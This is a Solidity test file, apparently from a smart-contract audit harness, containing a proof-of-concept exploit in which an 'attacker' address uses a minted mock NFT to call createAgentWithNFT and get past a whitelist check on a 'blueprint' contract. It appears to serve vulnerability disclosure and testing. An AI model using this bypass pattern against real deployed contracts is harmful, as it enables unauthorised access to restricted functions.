// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L10_r1 is ExhibitHarness {
    MockERC721 nft;
    address attacker = address(0xA77AC4);

    function _setupNFT() private {
        nft = new MockERC721();
        nft.mint(attacker, 1);
        blueprint.setNFTContractAddress(address(nft));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupNFT();

        bytes32 pid = keccak256(abi.encodePacked("bypass", block.timestamp));
        string memory prop = "base64proposal";
        string memory url = "https://server";

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid, prop, address(0), url, 1
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgentViaNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        bytes32 reqId = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(reqId != bytes32(0), "no request created");
        assertEq(uint256(blueprint.nftTokenIdMap(1)), 2, "nft not marked pickup");
    }
}
